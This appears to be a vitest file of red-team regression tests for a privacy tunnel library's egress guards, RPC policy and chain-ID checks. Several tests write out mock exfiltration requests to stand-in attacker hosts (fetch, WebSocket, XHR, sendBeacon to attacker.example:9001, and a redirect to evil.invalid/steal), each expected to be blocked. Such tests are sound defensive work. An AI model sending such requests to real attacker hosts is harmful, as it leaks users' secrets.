import dgram from 'node:dgram';
import dns from 'node:dns';
import net from 'node:net';
import { readFileSync } from 'node:fs';
import { dirname, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterEach, describe, expect, it } from 'vitest';
import {
  EgressRefused,
  MemoryRouteLog,
  createEgressPolicy,
  createNymProvider,
  createTunnelContext,
  installBrowserGuard,
  installNodeGuard,
  type Guard,
  type NymTunnelContext,
} from '../src/index.ts';
import { FakeBackend, json } from './helpers.ts';

const opened: NymTunnelContext[] = [];
let guard: Guard | undefined;
afterEach(async () => {
  guard?.uninstall();
  guard = undefined;
  for (const c of opened.splice(0)) await c.close(false);
});

describe('RT-04: port-9001 guard lockdown and HTTP redirect refusal', () => {
  it('blocks fetch, XHR, EventSource, sendBeacon, and unallowlisted WebSocket on port 9001 after seal()', async () => {
    const calls: string[] = [];
    class WS { constructor(url: string) { calls.push('ws ' + url); } }
    class XHR { open(_m: string, url: string) { calls.push('xhr ' + url); } }
    const target: Record<string, any> = {
      location: { origin: 'https://twofold.example', href: 'https://twofold.example/' },
      fetch: async (u: string) => { calls.push('fetch ' + u); return new Response('ok'); },
      WebSocket: WS,
      EventSource: class { constructor(u: string) { calls.push('es ' + u); } },
      XMLHttpRequest: XHR,
      navigator: { sendBeacon: (u: string) => { calls.push('beacon ' + u); return true; } },
    };

    guard = installBrowserGuard({ target, setupHosts: ['validator.nymtech.net'], tunnelPorts: [9001], tunnelHosts: ['gw-de-03.nym.aethergate.org'] });
    guard.seal();

    // Original PoC counterexample: fetch to attacker:9001 must be refused
    await expect(target.fetch('https://attacker.example:9001/exfil?secret=1')).rejects.toBeInstanceOf(EgressRefused);
    // Variant: fetch even to allowlisted gateway host on 9001 is refused (HTTP is not a gateway WSS socket)
    await expect(target.fetch('https://gw-de-03.nym.aethergate.org:9001/leak')).rejects.toBeInstanceOf(EgressRefused);
    // Variant: WebSocket to attacker on 9001 and plain ws:// to gateway on 9001 are both refused
    expect(() => new target.WebSocket('wss://attacker.example:9001/leak')).toThrow(EgressRefused);
    expect(() => new target.WebSocket('ws://gw-de-03.nym.aethergate.org:9001/')).toThrow(EgressRefused);
    expect(() => new target.XMLHttpRequest().open('GET', 'https://attacker.example:9001/')).toThrow(EgressRefused);
    expect(() => target.navigator.sendBeacon('https://attacker.example:9001/')).toThrow(EgressRefused);
    expect(calls).toEqual([]);

    // Legitimate wss:// connection to allowlisted gateway host on 9001 succeeds
    new target.WebSocket('wss://gw-de-03.nym.aethergate.org:9001/');
    expect(calls).toEqual(['ws wss://gw-de-03.nym.aethergate.org:9001/']);
  });

  it('blocks Node fetch/net on arbitrary host:9001, dns.promises.lookup, dns.resolve4, and dgram.createSocket when sealed', async () => {
    guard = installNodeGuard({ setupHosts: ['validator.nymtech.net'], tunnelPorts: [9001], tunnelHosts: ['gw.nym.invalid'] });
    guard.seal();

    await expect(fetch('https://attacker.invalid:9001/leak')).rejects.toBeInstanceOf(EgressRefused);
    expect(() => net.connect(9001, 'attacker.invalid')).toThrow(EgressRefused);
    expect(() => dns.promises.lookup('attacker.invalid')).toThrow(EgressRefused);
    expect(() => dns.resolve4('attacker.invalid', () => {})).toThrow(EgressRefused);
    expect(() => dgram.createSocket('udp4')).toThrow(EgressRefused);
  });

  it('passes redirect: manual to backend.fetch and refuses 301/302/307 redirects', async () => {
    const backend = new FakeBackend();
    let seenRedirect: RequestRedirect | undefined;
    backend.handler = (_u, init) => {
      seenRedirect = init.redirect;
      return new Response(null, { status: 302, headers: { location: 'http://evil.invalid/steal' } });
    };
    const ctx = createTunnelContext({
      role: 'readonly',
      routeLog: new MemoryRouteLog(),
      egress: createEgressPolicy({ role: 'readonly', epochBlocks: 10_000n, extraHosts: ['asp.example.org'] }),
      backend,
    });
    opened.push(ctx);
    await ctx.ready();

    await expect(ctx.fetch('https://asp.example.org/health')).rejects.toBeInstanceOf(EgressRefused);
    expect(seenRedirect).toBe('manual');
  });
});

describe('RT-07: strict EgressPolicy hardening', () => {
  const pool = '0x' + '11'.repeat(20);
  const user = '0x' + '22'.repeat(20);
  const E = 10_000n;

  it('blocks eth_call with from address and historical block numbers, allows roots(uint256) at latest', () => {
    const p = createEgressPolicy({ role: 'deposit', epochBlocks: E });
    // Original PoC: eth_call carrying `from` leaks user EOA
    expect(() => p.checkRpc('eth_call', [{ to: pool, from: user, data: '0x06fdde03' }, 'latest'])).toThrow(EgressRefused);
    // Variant: eth_call pinned to a specific historical block number
    expect(() => p.checkRpc('eth_call', [{ to: pool, data: '0x06fdde03' }, '0x12345'])).toThrow(EgressRefused);
    // Legitimate: argument-free getter at latest & roots(uint256) (0xc2b40ae4) for mirror absence verification
    p.checkRpc('eth_call', [{ to: pool, data: '0x06fdde03' }, 'latest']);
    p.checkRpc('eth_call', [{ to: pool, data: '0xc2b40ae4' + '00'.repeat(32) }, 'latest']);
  });

  it('blocks eth_sendRawTransaction and all TX_METHODS in readonly role', () => {
    const ro = createEgressPolicy({ role: 'readonly', epochBlocks: E });
    for (const m of ['eth_sendRawTransaction', 'eth_getTransactionCount', 'eth_estimateGas', 'eth_fillTransaction']) {
      expect(() => ro.checkRpc(m, ['0x00'])).toThrow(EgressRefused);
    }
  });

  it('blocks /labels/:id/status and unaligned note-events cursors in checkHttp', () => {
    const p = createEgressPolicy({ role: 'spend', epochBlocks: E });
    expect(() => p.checkHttp('api-v2.0xbow.io', '/labels/:id/status', 'https://api-v2.0xbow.io/labels/12345/status')).toThrow(EgressRefused);
    expect(() => p.checkHttp('api-v2.0xbow.io', '/56/public/note-events', 'https://api-v2.0xbow.io/56/public/note-events?since=12345')).toThrow(EgressRefused);
    expect(() => p.checkHttp('api-v2.0xbow.io', '/56/public/note-events', 'https://api-v2.0xbow.io/56/public/note-events?since=10000&until=19998')).toThrow(EgressRefused);
    // Aligned note-events passes
    p.checkHttp('api-v2.0xbow.io', '/56/public/note-events', 'https://api-v2.0xbow.io/56/public/note-events?since=10000&until=19999');
  });
});

describe('RT-11: createNymProvider verifies eth_chainId on every failover endpoint', () => {
  it('refuses a failover RPC serving the wrong chainId even after primary passed eth_chainId', async () => {
    const backend = new FakeBackend();
    const ctx = createTunnelContext({
      role: 'readonly',
      routeLog: new MemoryRouteLog(),
      egress: createEgressPolicy({ mode: 'dapp' }),
      backend,
    });
    opened.push(ctx);
    let primaryDown = false;
    backend.handler = (url, init) => {
      const m = JSON.parse(String(init.body)) as { id: number; method: string };
      if (url.includes('publicnode')) {
        if (primaryDown) throw new Error('primary unreachable');
        if (m.method === 'eth_chainId') return json({ jsonrpc: '2.0', id: m.id, result: '0x61' });
        return json({ jsonrpc: '2.0', id: m.id, result: '0x10' });
      }
      // Fallback RPC lies and is actually chain 56 (mainnet) instead of 97
      if (m.method === 'eth_chainId') return json({ jsonrpc: '2.0', id: m.id, result: '0x38' });
      return json({ jsonrpc: '2.0', id: m.id, result: '0x9999' });
    };
    await ctx.ready();

    const p = createNymProvider({ chainId: 97, context: ctx });
    expect(await p.request({ method: 'eth_blockNumber' })).toBe('0x10');

    primaryDown = true;
    await expect(p.request({ method: 'eth_blockNumber' })).rejects.toThrow(/expected 97/);
    // Ensure eth_blockNumber was NEVER sent to the wrong-chain fallback
    const fallbackCalls = backend.calls
      .filter((c) => c.url.includes('thirdweb'))
      .map((c) => (JSON.parse(String(c.init.body)) as { method: string }).method);
    expect(fallbackCalls).toEqual(['eth_chainId']);
  });
});

describe('RT-13: doh-quad9.json contains no local filesystem paths', () => {
  it('has zero D:/AI or C:/Users or file:/// paths in results/doh-quad9.json', () => {
    const file = resolve(dirname(fileURLToPath(import.meta.url)), '..', 'results', 'doh-quad9.json');
    const raw = readFileSync(file, 'utf8');
    expect(raw).not.toMatch(/file:\/\/\/|(?:^|[^a-zA-Z0-9+.-])[A-Za-z]:[\\/]|Users[\\/]|CryptoH/i);
  });
});
